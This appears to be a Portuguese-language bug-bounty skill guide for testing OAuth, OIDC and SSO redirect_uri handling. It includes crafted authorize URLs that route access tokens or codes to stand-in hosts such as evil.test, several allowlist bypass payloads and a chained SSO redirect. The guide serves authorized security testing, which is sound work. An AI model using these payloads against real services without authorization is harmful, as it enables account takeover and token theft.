---
title: Open Redirect — OAuth, OIDC e SSO (redirect_uri)
tags: [redir, open-redirect, oauth, oidc, sso, redirect-uri, token-leak, ato, allowlist]
upstream: hexbrainai.com class=REDIR (HackerOne #665651, #3099816, #972601, #292825, #108113, #3588801, #3933198)
---

# Open Redirect — OAuth, OIDC e SSO (`redirect_uri`)

> O `redirect_uri` é o open redirect de maior impacto: além de phishing, ele
> entrega **`code`/`token`** ao atacante → Account Takeover. A validação correta
> exige match exato do `redirect_uri` **registrado**; qualquer frouxidão vira
> ATO.

## Quando usar

- Existe fluxo "Login com X", OAuth/OIDC, SSO corporativo, "link de convite".
- Você vê `redirect_uri`, `callback_url`, `return_to`, `state`, `scope` na URL.
- Há um allowlist de `redirect_to` pós-login (SSO).

## 1. `redirect_uri` para domínio arbitrário

```
https://idp.alvo.com/oauth/authorize?client_id=...&response_type=token
  &redirect_uri=https%3A%2F%2Fevil.test%2Fauth%2Fcallback&state=...
```

Caso real (GSA/cloud.gov #665651): `response_type=token` + `redirect_uri`
arbitrário → o `access_token` é entregue a `evil.test`. ATO direto.

Regra: se o `redirect_uri` não é validado contra o registro exato, é ATO (não
"open redirect" de baixa severidade). Declare o vazamento de token.

## 2. Bypass de validação de `redirect_uri`

### 2.1. Subdomínio / sufixo

```
redirect_uri=https://nonexisting.alvo.com
redirect_uri=https://alvo.com.evil.test
```

Caso real (Ed #292825): `redirect_uri=https://nonexisting.edoverflow.com` era
aceito (allowlist por sufixo) e o `code` ia para o subdomínio — se esse
subdomínio for tomado (dangling CNAME), vira ATO. Ver skill de subdomain
takeover.

### 2.2. Path/caminho extra

```
redirect_uri=https://alvo.com/callback/../../evil
redirect_uri=https://alvo.com/callback@evil.test
redirect_uri=https://alvo.com%2f@evil.test
```

### 2.3. Non-ASCII que vira `?` após validar

Digits (#108113): `https://attacker.com%ff@www.periscope.tv` passa porque o
hostname é `periscope.tv`; ao emitir o `Location`, `%ff` → `?` e o host vira
`attacker.com`. Regra geral: **validação e emissão com parsers diferentes** →
teste um caractere que um normaliza e o outro não.

### 2.4. `scope` inválido troca o caminho

pixiv (#972601): mudar `scope` para um valor inválido e o `redirect_uri` para
domínio arbitrário → redirect aceito. Bugs de validação às vezes só aparecem
com outra combinação de parâmetros.

## 3. Vazamento de token/code — provar o impacto

O impacto não é "redireciona": é **o que vai junto**.

- `response_type=token` → `access_token` no fragmento/query.
- `response_type=code` → `code` (troque por token no endpoint do atacante).
- `state` ausente/estático → CSRF no fluxo (login CSRF/account linking).

Prove com um listener seu (redija o token real):

```
GET /auth/callback?code=XXXX&state=...   no seu domínio
```

Se o `code` chega, troque-o por token (se possível) ou mostre que o app do
atacante o aceitaria.

## 4. SSO pós-login (`redirect_to` allowlist)

Sistemas com SSO restringem `redirect_to` a uma allowlist de domínios. Um open
redirect **no próprio domínio** pode furar isso:

```
https://login.alvo.com/?redirect_to=https%3A%2F%2Falvo.com%2Fopenverse%2Fopenverse%40evil.test%2F
```

Caso real (WordPress.org #3933198): o payload é um `*.wordpress.org` URL
(`parse_url(...HOST)` = `wordpress.org`), passa na allowlist de SSO, e então o
open redirect do tema leva para `evil.test`. Regra: procure um open redirect
**same-origin** que o SSO aceite e encadeie.

## 5. `callback_url` / `host` em SDK de login

- `callback_url` deve casar o domínio registrado do app (ver 2.3).
- `host`/`origin` também são sinks — teste host header e userinfo.
- Deeplinks de login mobile (`intent://`, esquema custom) → ver
  `redir-protocolos-e-deeplinks`.

## 6. Onde procurar

- Botões "Login com Google/GitHub/Apple", SSO corporativo.
- `client_id` público no JS → monte a URL de `authorize` você mesmo.
- Links de "continuar após login", "voltar para o app".
- Endpoints `/auth/callback`, `/oauth/authorize`, `/sso`, `/login?return_to=`.

## Evidência mínima (`record_finding`)

- `evidence`: a URL de `authorize` com o `redirect_uri` malicioso **e** o
  `Location`/callback recebendo `code`/`token` no seu domínio.
- `control_evidence`: `redirect_uri` legítimo → callback no domínio do app.
- `impact`: ATO — descreva o token/code capturado e o que ele permite.

## Cobertura (`record_coverage`)

- `redirect-uri` — validação exata ou frouxa?
- `bypass` — subdomínio / path / userinfo / non-ASCII?
- `token` — `code`/`token` chega ao atacante?
- `sso-allowlist` — encadeou com open redirect same-origin?

## Falsos positivos e kill signals

- `redirect_uri` inválido retorna erro e **nenhum** redirect → sem achado.
- `code` é de uso único e já consumido/curto, mas você não o recebeu → sem
  vazamento; registre a limitação.
- Validação por match exato do registro + PKCE → sem bypass prático.
- Redirect para subdomínio **do próprio alvo** sem caminho de takeover → impacto
  baixo (só phishing); registre como tal.

## Orçamento e parada

- Foque em **um** fluxo OAuth: mude `redirect_uri` e observe o callback.
- Um `code`/`token` capturado prova o ATO; não repita em todos os client_ids.
- Se a validação é exata e PKCE está presente, registre e siga.
